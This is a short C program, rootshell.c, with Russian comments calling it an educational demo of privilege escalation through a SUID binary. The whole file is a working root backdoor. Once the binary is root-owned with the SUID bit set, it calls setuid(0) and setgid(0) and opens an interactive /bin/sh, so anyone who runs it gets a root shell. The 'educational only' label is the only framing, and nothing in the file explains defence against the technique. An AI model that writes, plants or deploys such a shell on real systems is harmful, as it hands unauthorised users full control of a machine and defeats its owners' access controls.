/*
 * rootshell.c — SUID-шелл для демонстрации эскалации привилегий.
 * ⚠️ ТОЛЬКО ДЛЯ УЧЕБНЫХ ЦЕЛЕЙ.
 *
 * Идея: если у этого бинарника выставлен SUID-бит и владелец — root,
 * то ЛЮБОЙ пользователь, запустивший его, получает shell от имени root.
 * SUID работает на уровне файловой системы и не зависит от Linux capabilities.
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(void) {
    printf("[!] SUID Shell — educational demo\n");
    printf("[*] real uid=%d  effective uid=%d\n", getuid(), geteuid());

    /* Поднимаем реальный UID/GID до эффективного (root, т.к. владелец файла — root) */
    if (setuid(0) != 0 || setgid(0) != 0) {
        printf("[-] setuid(0) failed — SUID-бит не сработал (защита включена?)\n");
    }

    printf("[*] after setuid(0): uid=%d  euid=%d\n", getuid(), geteuid());
    printf("[*] spawning shell...\n\n");

    /* Наследуем окружение и запускаем интерактивный shell от root */
    execl("/bin/sh", "sh", (char *)NULL);
    return 0;
}
